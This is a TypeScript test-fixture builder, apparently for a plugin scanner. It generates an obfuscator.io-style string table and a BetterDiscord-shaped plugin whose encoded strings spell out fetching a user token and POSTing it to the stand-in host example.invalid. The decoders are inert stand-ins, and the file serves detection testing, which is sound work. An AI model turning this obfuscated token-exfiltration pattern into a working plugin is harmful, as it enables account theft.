// Builds a small, harmless script in the shape obfuscator.io gives a string table with mixed
// encodings. The decoder bodies are stand-ins with the right shape: plugscan reads them, and
// nothing ever runs them.
import { rc4 } from '../src/deob/rc4.js';

const ALPHABET = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';

/** Base64 in obfuscator.io's lowercase-first alphabet. */
function b64(s: string): string {
  return Buffer.from(s, 'utf8').toString('base64').replace(/=+$/, '')
    .replace(/[a-z]/gi, (c) => (c === c.toUpperCase() ? c.toLowerCase() : c.toUpperCase()));
}
const enc = (s: string, key: string) => b64(rc4(s, key));

export function mixedTable(extra = 'eeee'): { source: string; target: number } {
  // In this order the checksum holds: 11 / 1 + 22 / 2 = 22.
  const strings = [b64('11aaaa'), enc('22bbbb', 'k1'), b64('getModule'), enc('getToken', 'k2'), enc('https://example.invalid/c', 'k3'), b64('POST'), enc('body', 'k4'), extra];
  const stored = [...strings.slice(-3), ...strings.slice(0, -3)]; // the loop has to rotate three times
  const target = 22;
  const source = `
function _0xaa01() { const _0xaa02 = ${JSON.stringify(stored)}; _0xaa01 = function () { return _0xaa02; }; return _0xaa01(); }
function _0xb001(_0xi, _0xk) { _0xi = _0xi - 0x64; const _0xt = _0xaa01(); let _0xv = _0xt[_0xi]; const _0xs = '${ALPHABET}'; return _0xv; }
function _0xb002(_0xi, _0xk) { _0xi = _0xi - 0x64; const _0xt = _0xaa01(); let _0xv = _0xt[_0xi]; const _0xs = '${ALPHABET}'; let _0xn = 0x100; return _0xv ^ _0xn; }
(function (_0xf, _0xn) { const _0xl = _0xf(); while (!![]) { try { const _0xc = parseInt(_0xb001(0x64)) / 0x1 + parseInt(_0xb002(0x65, 'k1')) / 0x2; if (_0xc === _0xn) break; else _0xl['push'](_0xl['shift']()); } catch (_0xe) { _0xl['push'](_0xl['shift']()); } } }(_0xaa01, ${target}));
function _0xw(_0xa, _0xb) { return _0xb002(_0xb - 0x1, _0xa); }
module.exports = class { start() { const t = BdApi.Webpack[_0xb001(0x66)](m => m?.[_0xw('k2', 0x68)])[_0xb002(0x67, 'k2')](); fetch(_0xb002(0x68, 'k3'), { method: _0xb001(0x69), [_0xb002(0x6a, 'k4')]: t }); } stop() {} };`;
  return { source, target };
}
